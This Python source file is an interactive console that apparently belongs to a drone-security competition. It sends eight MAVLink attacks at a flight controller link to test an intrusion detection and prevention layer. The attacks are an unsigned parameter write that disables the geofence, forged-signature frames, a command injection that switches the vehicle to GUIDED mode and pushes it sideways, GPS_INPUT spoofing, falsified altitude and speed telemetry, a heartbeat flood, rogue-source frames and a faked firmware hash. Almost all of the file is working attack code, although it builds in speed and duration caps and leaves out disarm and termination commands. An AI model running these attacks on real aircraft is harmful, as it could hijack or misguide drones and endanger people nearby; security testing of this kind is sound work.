"""AegisFlight Stage-3 All-6-Attack & MAVLink Signing Competition Console.

Judge-friendly, single-keypress interactive console for PUSHPAK Grand Challenge Stage 3.
Connects to ``gcs_lr900_splitter.py`` (TCP 127.0.0.1:5760 by default) alongside Mission
Planner and the AegisFlight Frontend (:8000), or to local SITL (--udp 127.0.0.1:14555).

SAFETY GUARDRAILS (hard-coded):
  - Strictly excludes DISARM (400), FORCE_DISARM (21196), FLIGHTTERMINATION (185),
    NAV_LAND (21), NAV_RETURN_TO_LAUNCH (20), and RC_CHANNELS_OVERRIDE (70).
  - Gentle trajectory nudge [3] is hard-capped to <= 1.0 m/s lateral velocity and <= 4.0 s.
  - Nothing transmits until the operator explicitly presses a numbered key (1-8).
  - Always verify PROPS OFF on the bench before outdoor flight.
"""
from __future__ import annotations

import argparse
import hashlib
import os
import socket
import struct
import sys
import threading
import time
from typing import Callable

from pymavlink.dialects.v20 import ardupilotmega as mav2

# ANSI styling (enabled on Windows 10/11 terminals)
if os.name == "nt":
    os.system("")

CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
RED = "\033[91m"
MAGENTA = "\033[95m"
WHITE = "\033[97m"
DIM = "\033[2m"
BOLD = "\033[1m"
RESET = "\033[0m"

# ArduCopter custom_mode numbers
_COPTER_MODES = {
    0: "STABILIZE",
    2: "ALT_HOLD",
    3: "AUTO",
    4: "GUIDED",
    5: "LOITER",
    6: "RTL",
    7: "CIRCLE",
    9: "LAND",
    16: "POSHOLD",
    17: "BRAKE",
}

# Hard safety caps for gentle flight shifts
MAX_NUDGE_VEL_MS = 1.0
MAX_NUDGE_DURATION_S = 4.0
MAVLINK_EPOCH = 1420070400  # 2015-01-01T00:00:00Z


def _load_signing_key(spec: str | None) -> bytes | None:
    """Load a 32-byte MAVLink-2 signing key from a hex string or file path."""
    if not spec:
        return None
    if os.path.isfile(spec):
        raw = open(spec, "rb").read()
        if len(raw) == 32:
            return raw
        text = raw.decode("utf-8", errors="ignore").strip()
        if len(text) == 64:
            return bytes.fromhex(text)
        return hashlib.sha256(raw).digest()
    cleaned = spec.strip()
    if len(cleaned) == 64:
        try:
            return bytes.fromhex(cleaned)
        except ValueError:
            pass
    return hashlib.sha256(cleaned.encode("utf-8")).digest()


def _pack_signed(msg: object, sysid: int, compid: int, seq: int, secret_key: bytes, link_id: int = 1) -> bytes:
    """Pack a MAVLink v2 message with a valid CRC and valid 13-byte MAVLink v2 SHA-256 signature."""
    enc = mav2.MAVLink(None, srcSystem=sysid, srcComponent=compid)
    enc.seq = seq
    enc.signing.secret_key = secret_key
    enc.signing.link_id = link_id
    enc.signing.sign_outgoing = True
    enc.signing.timestamp = int((time.time() - MAVLINK_EPOCH) * 1e5) & 0xFFFFFFFFFFFF
    return bytes(msg.pack(enc))


def _pack_bad_signature(msg: object, sysid: int, compid: int, seq: int, link_id: int = 0) -> bytes:
    """Pack a MAVLink v2 message with a VALID CRC and an INVALID 6-byte MAC for signature-rejection testing."""
    raw = bytearray(_pack_signed(msg, sysid, compid, seq, b"\x00" * 32, link_id=link_id))
    # Flip the 6-byte MAC trailer (CRC stays valid so MAVLink parser reaches signature verification)
    raw[-6:] = os.urandom(6)
    return bytes(raw)


class LiveTransport:
    """Auto-reconnecting TCP (splitter) or UDP (SITL) MAVLink client with live FC status parser."""

    def __init__(self, host: str, port: int, udp: bool = False) -> None:
        self.host = host
        self.port = port
        self.udp = udp
        self._sock: socket.socket | None = None
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self.connected = False
        self.rx_bytes = 0
        self.tx_bytes = 0
        self.tx_frames = 0
        self.fc_mode = "UNKNOWN"
        self.fc_armed: bool | None = None
        self.fc_last_hb = 0.0
        self.fc_lat = 19.1334000
        self.fc_lon = 72.9133000
        self.fc_alt_m = 25.0
        self._rx_buf = bytearray()
        self._connect()
        if not self.udp:
            threading.Thread(target=self._rx_loop, daemon=True).start()

    def _connect(self) -> None:
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None
        if self.udp:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock = s
            self.connected = True
            return
        try:
            s = socket.create_connection((self.host, self.port), timeout=3.0)
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            s.settimeout(0.3)
            self._sock = s
            self.connected = True
        except OSError:
            self._sock = None
            self.connected = False

    def _parse_rx_mavlink(self, chunk: bytes) -> None:
        """Lightweight passive parser to display live FC mode / armed state to judges."""
        self._rx_buf.extend(chunk)
        buf = self._rx_buf
        while len(buf) >= 12:
            idx = buf.find(0xFD)
            if idx < 0:
                buf.clear()
                return
            if idx > 0:
                del buf[:idx]
            if len(buf) < 12:
                return
            plen = buf[1]
            incompat = buf[2]
            flen = 10 + plen + 2 + (13 if (incompat & 0x01) else 0)
            if len(buf) < flen:
                return
            sysid = buf[5]
            compid = buf[6]
            msgid = buf[7] | (buf[8] << 8) | (buf[9] << 16)
            payload = bytes(buf[10 : 10 + plen])
            del buf[:flen]
            if sysid == 1 and compid == 1:
                if msgid == 0 and len(payload) >= 7:
                    custom_mode = struct.unpack_from("<I", payload, 0)[0]
                    base_mode = payload[6]
                    self.fc_mode = _COPTER_MODES.get(custom_mode, f"MODE_{custom_mode}")
                    self.fc_armed = bool(base_mode & 0x80)
                    self.fc_last_hb = time.time()
                elif msgid == 33 and len(payload) >= 16:
                    _t, lat_e7, lon_e7, alt_mm = struct.unpack_from("<Iiii", payload, 0)
                    if lat_e7 != 0 and lon_e7 != 0:
                        self.fc_lat = lat_e7 / 1e7
                        self.fc_lon = lon_e7 / 1e7
                        self.fc_alt_m = alt_mm / 1000.0

    def _rx_loop(self) -> None:
        while not self._stop.is_set():
            s = self._sock
            if s is None:
                self.connected = False
                time.sleep(0.5)
                with self._lock:
                    self._connect()
                continue
            try:
                data = s.recv(4096)
                if not data:
                    with self._lock:
                        if self._sock is s:
                            self._sock = None
                            self.connected = False
                else:
                    self.rx_bytes += len(data)
                    self._parse_rx_mavlink(data)
            except socket.timeout:
                continue
            except OSError:
                with self._lock:
                    if self._sock is s:
                        self._sock = None
                        self.connected = False
                time.sleep(0.3)

    def send(self, frame: bytes) -> bool:
        with self._lock:
            for attempt in range(2):
                try:
                    if self._sock is None:
                        self._connect()
                    if self._sock is None:
                        return False
                    if self.udp:
                        self._sock.sendto(frame, (self.host, self.port))
                    else:
                        self._sock.sendall(frame)
                    self.tx_bytes += len(frame)
                    self.tx_frames += 1
                    return True
                except OSError:
                    self.connected = False
                    if attempt == 1:
                        return False
                    self._connect()
        return False

    def close(self) -> None:
        self._stop.set()
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass


class Stage3AttackSuite:
    """Encapsulates all 8 Stage-3 competition attack/signing probes with safety caps."""

    def __init__(
        self,
        transport: LiveTransport,
        signing_key: bytes | None = None,
        nudge_vel_ms: float = 0.6,
        nudge_duration_s: float = 3.0,
    ) -> None:
        self.tx = transport
        self.signing_key = signing_key
        self.nudge_vel_ms = max(0.2, min(float(nudge_vel_ms), 0.8))
        self.nudge_duration_s = max(1.0, min(float(nudge_duration_s), 3.5))
        self.cancel_event = threading.Event()
        self._seq = 0

    def _next_seq(self) -> int:
        s = self._seq
        self._seq = (self._seq + 1) % 256
        return s

    def _sleep_cancelable(self, seconds: float) -> bool:
        """Sleep up to ``seconds``; returns True if cancelled."""
        return self.cancel_event.wait(seconds)

    def _banner(self, key: str, title: str, expected_ids: str, expected_ips: str) -> None:
        print(f"\n{BOLD}{RED}>>> [ATTACK {key}] {title}{RESET}")
        print(f"    {YELLOW}Expected IDS:{RESET} {expected_ids}")
        print(f"    {GREEN}Expected IPS:{RESET} {expected_ips}")

    def _done(self, key: str, sent: int, detail: str) -> None:
        status = f"{YELLOW}STOPPED EARLY{RESET}" if self.cancel_event.is_set() else f"{GREEN}COMPLETE{RESET}"
        print(f"    [{status}] Attack [{key}] sent {sent} frames — {detail}\n")

    # [1] Layer A: Unsigned Rogue PARAM_SET (tests MAVLink Signing + Semantic Firewall)
    def attack_1_unsigned_param_tamper(self) -> int:
        self._banner(
            "1",
            "UNSIGNED ROGUE PARAM_SET (sysid=200, FENCE_ENABLE=0)",
            "COMMAND_INJECTION / MAVLINK_ANOMALY (unsigned rogue param write)",
            "MAVLink v2 Signing + Semantic Firewall DROP inline (0 physical shift)",
        )
        enc = mav2.MAVLink(None, srcSystem=200, srcComponent=190)
        sent = 0
        for _ in range(16):
            enc.seq = self._next_seq()
            raw = bytes(enc.param_set_encode(1, 1, b"FENCE_ENABLE", 0.0, mav2.MAV_PARAM_TYPE_INT8).pack(enc))
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.25):
                break
        self._done("1", sent, "Check Jetson dropped_unsigned & Frontend alert")
        return sent

    # [2] Layer A: Forged GCS sysid=255 Bad-Signature Probe (tests MAVLink MAC check)
    def attack_2_forged_bad_signature(self) -> int:
        self._banner(
            "2",
            "FORGED GCS BAD-SIGNATURE PROBE (sysid=255, invalid 13B MAC)",
            "MAVLINK_ANOMALY (sig_invalid_count > 0)",
            "MAVLink v2 MAC verification DROPS inline (dropped_bad_signature)",
        )
        enc = mav2.MAVLink(None, srcSystem=255, srcComponent=190)
        sent = 0
        for _ in range(16):
            msg = enc.param_set_encode(1, 1, b"FENCE_ENABLE", 0.0, mav2.MAV_PARAM_TYPE_INT8)
            raw = _pack_bad_signature(msg, 255, 190, self._next_seq())
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.25):
                break
        self._done("2", sent, "Check dropped_bad_signature on Jetson/Frontend")
        return sent

    # [3] Layer B: Gentle Command Injection (AUTO/LOITER -> GUIDED + 0.8 m/s gentle lateral nudge)
    def attack_3_gentle_command_injection(self) -> int:
        signed_note = "SIGNED (reaches FC -> physical shift -> IPS RESTORE)" if self.signing_key else "UNSIGNED (sysid=200 -> blocked if signing strict)"
        self._banner(
            "3",
            f"GENTLE COMMAND INJECTION — GUIDED + {self.nudge_vel_ms:.1f} m/s nudge ({self.nudge_duration_s:.1f} s) [{signed_note}]",
            "COMMAND_INJECTION (unauthorized mode flip / rapid command cadence)",
            "IPS sends signed RESTORE_<mode> (~0.2 s) -> smooth return to original track",
        )
        enc = mav2.MAVLink(None, srcSystem=200, srcComponent=190)
        sent = 0
        # 1. Request GUIDED mode (ArduCopter custom_mode=4) — strictly NO DISARM/LAND/RTL
        for _ in range(2):
            seq = self._next_seq()
            msg = enc.command_long_encode(1, 1, 176, 0, 1.0, 4.0, 0, 0, 0, 0, 0)
            if self.signing_key:
                raw = _pack_signed(msg, 200, 190, seq, self.signing_key)
            else:
                enc.seq = seq
                raw = bytes(msg.pack(enc))
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.15):
                break
        # 2. Gentle velocity-only lateral nudge (North = +nudge_vel_ms, East = 0, Down = 0)
        # type_mask 0b0000111111000111 = 3527 -> ignore pos, accel, yaw; use vx, vy, vz only
        ticks = int(self.nudge_duration_s / 0.2)
        for _ in range(ticks):
            seq = self._next_seq()
            msg = enc.set_position_target_local_ned_encode(
                0, 1, 1,
                mav2.MAV_FRAME_LOCAL_NED,
                3527,
                0.0, 0.0, 0.0,
                self.nudge_vel_ms, 0.0, 0.0,
                0.0, 0.0, 0.0,
                0.0, 0.0,
            )
            if self.signing_key:
                raw = _pack_signed(msg, 200, 190, seq, self.signing_key)
            else:
                enc.seq = seq
                raw = bytes(msg.pack(enc))
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.2):
                break
        self._done("3", sent, f"Mode now: {self.tx.fc_mode} — watch IPS RESTORE counter-command")
        return sent

    # [4] GPS Spoofing — Calibrated Gentle Horizontal Drift (+0.6 m/s North, 1.5 -> 7.5 m over 5 s, vz=0)
    def attack_4_gentle_gps_spoofing(self) -> int:
        sig_tag = "SIGNED GPS_INPUT -> Pixhawk EKF" if self.signing_key else "UNSIGNED GPS_INPUT + GCS telemetry"
        self._banner(
            "4",
            f"GPS SPOOFING — Gentle Horizontal Drift (+0.6 m/s North, 1.5->7.5 m, HDOP 6.5, 5 s) [{sig_tag}]",
            "GPS_SPOOFING (pos_residual_m / CUSUM drift / eph & sat drop vs 20-26 sat baseline)",
            "IPS SANITIZE_GPS clamps spoofed fix + smooth ALT_HOLD escalation",
        )
        enc_fc = mav2.MAVLink(None, srcSystem=1, srcComponent=1)
        enc_gcs = mav2.MAVLink(None, srcSystem=255, srcComponent=190)
        sent = 0
        base_lat = self.tx.fc_lat
        base_lon = self.tx.fc_lon
        base_alt = self.tx.fc_alt_m
        # GPS epoch: 1980-01-06T00:00:00Z = 315964800 Unix
        for i in range(25):  # 5.0 s @ 5 Hz
            now = time.time()
            drift_m = 1.5 + i * 0.25  # gentle ramp 1.5 m -> 7.5 m (stays safely inside 20 m fence, 0 vertical shift)
            spoof_lat = int((base_lat + drift_m / 111_111.0) * 1e7)
            spoof_lon = int(base_lon * 1e7)
            alt_mm = int(base_alt * 1000.0)

            # 1) Uplink GPS_INPUT (msgid=232) for real Pixhawk with GPS1_TYPE=14
            gps_sec = max(0.0, now - 315964800.0 + 18.0)
            gps_week = int(gps_sec // 604800)
            gps_week_ms = int((gps_sec % 604800) * 1000)
            gps_in_msg = enc_gcs.gps_input_encode(
                int(now * 1e6),  # time_usec
                0,               # gps_id (0 = GPS1_TYPE=14; physical puck stays untouched on GPS2/SERIAL4)
                0,               # ignore_flags (all fields valid)
                gps_week_ms,     # time_week_ms
                gps_week,        # time_week
                4,               # fix_type=4 (DGPS) so GPS_AUTO_SWITCH=1 switches from physical GPS2 -> GPS1
                spoof_lat,       # lat (degE7)
                spoof_lon,       # lon (degE7)
                float(base_alt), # alt (m) — strictly unchanged (0 vertical climb)
                6.5,             # hdop (degraded vs real 0.57-0.71 baseline)
                6.5,             # vdop
                0.6,             # vn (gentle +0.6 m/s North drift)
                0.0,             # ve
                0.0,             # vd (strictly 0 vertical velocity)
                1.2,             # speed_accuracy (m/s)
                6.5,             # horiz_accuracy (m)
                6.5,             # vert_accuracy (m)
                7,               # satellites_visible (sharp drop vs real 20-26 sats)
            )
            seq_in = self._next_seq()
            if self.signing_key:
                raw_in = _pack_signed(gps_in_msg, 255, 190, seq_in, self.signing_key)
            else:
                enc_gcs.seq = seq_in
                raw_in = bytes(gps_in_msg.pack(enc_gcs))
            if self.tx.send(raw_in):
                sent += 1

            # 2) Mirror GLOBAL_POSITION_INT + GPS_RAW_INT for SITL / GCS-only detection
            enc_fc.seq = self._next_seq()
            raw_gpi = bytes(
                enc_fc.global_position_int_encode(
                    int(now * 1000) & 0xFFFFFFFF,
                    spoof_lat, spoof_lon, alt_mm, alt_mm,
                    0, 0, 0, 0,
                ).pack(enc_fc)
            )
            enc_fc.seq = self._next_seq()
            raw_gps = bytes(
                enc_fc.gps_raw_int_encode(
                    int(now * 1e6),
                    3, spoof_lat, spoof_lon, alt_mm,
                    650, 650, 60, 0, 7,  # fix_type=3, eph=6.50m, epv=6.50m, sats=7
                ).pack(enc_fc)
            )
            if self.tx.send(raw_gpi):
                sent += 1
            if self.tx.send(raw_gps):
                sent += 1
            if self._sleep_cancelable(0.2):
                break
        self._done("4", sent, "Check Frontend GPS_SPOOFING + IPS SANITIZE_GPS / ALT_HOLD")
        return sent

    # [5] Telemetry Manipulation — Calibrated Gentle Altitude (+7.5 m) & Speed (+4.5 m/s) Bias
    def attack_5_telemetry_manipulation(self) -> int:
        self._banner(
            "5",
            "TELEMETRY MANIPULATION — Altitude (+7.5 m) & VFR Speed (+4.5 m/s) Bias (5 s)",
            "TELEMETRY_MANIPULATION (GPS/baro alt diff + VFR speed mismatch)",
            "IPS FrameSanitizer clamps spoofed alt/speed back to golden anchor",
        )
        enc = mav2.MAVLink(None, srcSystem=1, srcComponent=1)
        sent = 0
        for _ in range(25):  # 5.0 s @ 5 Hz
            enc.seq = self._next_seq()
            raw = bytes(
                enc.vfr_hud_encode(
                    4.5, 4.5, 90, 45, self.tx.fc_alt_m + 7.5, 0.0
                ).pack(enc)
            )
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.2):
                break
        self._done("5", sent, "Check Frontend TELEMETRY_MANIPULATION + SANITIZE_ALT / SPEED_CLAMP")
        return sent

    # [6] DoS — Heartbeat / Telemetry Rate Flood (45 Hz burst, 4 s — calibrated to 62 Hz real link)
    def attack_6_dos_rate_flood(self) -> int:
        self._banner(
            "6",
            "DoS — HEARTBEAT / TELEMETRY RATE FLOOD (sysid=200 @ ~45 Hz, 4 s)",
            "DOS (heartbeat_rate_hz > 15 Hz / message flood)",
            "IPS RATE_LIMIT gatekeeper engages after 0.6 s (control link preserved, ~945 B/s <= 2800 B/s LR900 cap)",
        )
        enc = mav2.MAVLink(None, srcSystem=200, srcComponent=190)
        sent = 0
        for _ in range(180):  # ~4 s @ 45 Hz (~945 B/s: noticeable HUD stutter, zero LR900 brownout)
            enc.seq = self._next_seq()
            raw = bytes(enc.heartbeat_encode(mav2.MAV_TYPE_GCS, mav2.MAV_AUTOPILOT_INVALID, 0, 0, 0).pack(enc))
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.022):
                break
        self._done("6", sent, "Check Frontend DOS + IPS RATE_LIMIT")
        return sent

    # [7] MAVLink Anomaly — Rogue Transmitter + Sequence Scramble (5 s)
    def attack_7_mavlink_anomaly(self) -> int:
        self._banner(
            "7",
            "MAVLINK ANOMALY — Rogue SysID 200 + Scrambled Sequence Gaps (5 s)",
            "MAVLINK_ANOMALY (rogue telemetry source + max_seq_gap > 30)",
            "IPS QUARANTINE drops all SysID 200 frames inline",
        )
        enc = mav2.MAVLink(None, srcSystem=200, srcComponent=190)
        sent = 0
        seq = 0
        for _ in range(25):
            seq = (seq + 47) % 256  # deliberate sequence gap of 46
            enc.seq = seq
            raw = bytes(enc.heartbeat_encode(mav2.MAV_TYPE_GCS, mav2.MAV_AUTOPILOT_INVALID, 0, 0, 0).pack(enc))
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.2):
                break
        self._done("7", sent, "Check Frontend MAVLINK_ANOMALY + IPS QUARANTINE")
        return sent

    # [8] Firmware Integrity — Tampered AUTOPILOT_VERSION Hash
    def attack_8_firmware_tamper(self) -> int:
        self._banner(
            "8",
            "FIRMWARE INTEGRITY — Tampered AUTOPILOT_VERSION Custom Hash",
            "FIRMWARE_INTEGRITY (allowlist mismatch on flight_custom_version)",
            "IPS PREARM_LOCK (disarmed) or PILOT_TAKEOVER escalation (armed — never disarms in air)",
        )
        enc = mav2.MAVLink(None, srcSystem=1, srcComponent=1)
        sent = 0
        for _ in range(6):
            enc.seq = self._next_seq()
            raw = bytes(
                enc.autopilot_version_encode(
                    capabilities=0,
                    flight_sw_version=0x040703FF,
                    middleware_sw_version=0,
                    os_sw_version=0,
                    board_version=0,
                    flight_custom_version=b"deadbeef",
                    middleware_custom_version=b"\x00" * 8,
                    os_custom_version=b"\x00" * 8,
                    vendor_id=0x2DAE,
                    product_id=0x1058,
                    uid=0,
                ).pack(enc)
            )
            if self.tx.send(raw):
                sent += 1
            if self._sleep_cancelable(0.4):
                break
        self._done("8", sent, "Check Frontend FIRMWARE_INTEGRITY + PREARM_LOCK / PILOT_TAKEOVER")
        return sent


def _print_menu(tx: LiveTransport, has_key: bool) -> None:
    link = f"{GREEN}CONNECTED{RESET}" if tx.connected else f"{RED}RECONNECTING...{RESET}"
    hb_age = time.time() - tx.fc_last_hb if tx.fc_last_hb > 0 else 999.0
    hb_str = f"{GREEN}{hb_age:.1f}s ago{RESET}" if hb_age < 3.0 else f"{YELLOW}no HB{RESET}"
    armed_str = f"{RED}ARMED{RESET}" if tx.fc_armed is True else (f"{GREEN}DISARMED{RESET}" if tx.fc_armed is False else "UNKNOWN")
    sig_str = f"{GREEN}KEY LOADED (Layer B signed nudge enabled){RESET}" if has_key else f"{YELLOW}NO KEY (unsigned probes only){RESET}"
    proto = "UDP" if tx.udp else "TCP"

    print(f"{BOLD}{CYAN}{'=' * 78}{RESET}")
    print(f"{BOLD}{WHITE}  AEGISFLIGHT STAGE-3 COMPETITION CONSOLE  |  PUSHPAK GRAND CHALLENGE{RESET}")
    print(f"{CYAN}{'=' * 78}{RESET}")
    print(f"  Endpoint : {proto} {tx.host}:{tx.port} [{link}]   RX={tx.rx_bytes}B  TX={tx.tx_frames} frames")
    print(f"  Vehicle  : Mode={BOLD}{tx.fc_mode}{RESET}  State={armed_str}  Last HB={hb_str}")
    print(f"  Signing  : {sig_str}")
    print(f"{CYAN}{'-' * 78}{RESET}")
    print(f"  {BOLD}PRESS A SINGLE NUMBER KEY TO INJECT (0 = stop, 9 = refresh status, q = quit):{RESET}")
    print(f"  {YELLOW}[1]{RESET} MAVLink Signing Block   — Unsigned Rogue PARAM_SET (FENCE_ENABLE=0)")
    print(f"  {YELLOW}[2]{RESET} MAVLink Signing Block   — Forged GCS sysid=255 Bad-Signature MAC")
    print(f"  {RED}[3]{RESET} Command Injection       — Gentle GUIDED + 0.6 m/s Nudge, 3 s (IPS RESTORE)")
    print(f"  {RED}[4]{RESET} GPS Spoofing            — Gentle Horizontal Drift 1.5->7.5 m, 0 alt (IPS ALT_HOLD)")
    print(f"  {MAGENTA}[5]{RESET} Telemetry Manipulation  — +7.5 m Altitude & +4.5 m/s Speed Bias (IPS CLAMP)")
    print(f"  {MAGENTA}[6]{RESET} DoS Rate Flood          — 45 Hz Rogue Heartbeat Burst, 4 s (IPS RATE_LIMIT)")
    print(f"  {CYAN}[7]{RESET} MAVLink Anomaly         — Rogue SysID 200 + Seq Gaps (IPS QUARANTINE)")
    print(f"  {CYAN}[8]{RESET} Firmware Tamper         — Mismatched AUTOPILOT_VERSION Hash (IPS LOCK)")
    print(f"  {DIM}[9] Refresh Live Vehicle/Link Status   [0] Stop Active Probe   [q] Quit{RESET}")
    print(f"{CYAN}{'=' * 78}{RESET}")


def _read_single_key() -> str:
    """Single-keypress reader on Windows TTY (instant 1-key trigger for judges); falls back to input()."""
    if os.name == "nt" and sys.stdin.isatty():
        import msvcrt

        ch = msvcrt.getwch()
        if ch in ("\x03", "\x1b"):
            return "q"
        return ch.strip().lower()
    return input("Press key [1-9, 0, q] > ").strip().lower()


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--host", default="127.0.0.1", help="Target host (default: 127.0.0.1)")
    ap.add_argument("--port", type=int, default=5760, help="Target port (5760=splitter TCP, 14555=SITL UDP)")
    ap.add_argument("--udp", action="store_true", help="Use UDP instead of TCP (for SITL)")
    ap.add_argument("--sign-key", default=None, help="Optional 32B hex/file MAVLink-2 signing key for Layer-B signed nudge [3]")
    ap.add_argument("--nudge-vel", type=float, default=0.6, help="Gentle nudge velocity m/s for [3] (hard-capped <= 0.8)")
    ap.add_argument("--nudge-sec", type=float, default=3.0, help="Gentle nudge duration s for [3] (hard-capped <= 3.5)")
    args = ap.parse_args()

    key = _load_signing_key(args.sign_key)
    tx = LiveTransport(args.host, args.port, udp=args.udp)
    suite = Stage3AttackSuite(tx, signing_key=key, nudge_vel_ms=args.nudge_vel, nudge_duration_s=args.nudge_sec)

    dispatch: dict[str, Callable[[], int]] = {
        "1": suite.attack_1_unsigned_param_tamper,
        "2": suite.attack_2_forged_bad_signature,
        "3": suite.attack_3_gentle_command_injection,
        "4": suite.attack_4_gentle_gps_spoofing,
        "5": suite.attack_5_telemetry_manipulation,
        "6": suite.attack_6_dos_rate_flood,
        "7": suite.attack_7_mavlink_anomaly,
        "8": suite.attack_8_firmware_tamper,
    }

    _print_menu(tx, key is not None)
    try:
        while True:
            sys.stdout.write(f"{BOLD}Ready (press 1-8, 9=status, q=quit) > {RESET}")
            sys.stdout.flush()
            k = _read_single_key()
            print(k)
            if k == "q":
                break
            if k == "9":
                _print_menu(tx, key is not None)
                continue
            if k == "0":
                suite.cancel_event.set()
                print(f"{GREEN}[OK] Active probe cancelled.{RESET}")
                continue
            fn = dispatch.get(k)
            if fn is None:
                continue
            suite.cancel_event.clear()
            fn()
    except (KeyboardInterrupt, EOFError):
        pass
    finally:
        suite.cancel_event.set()
        tx.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
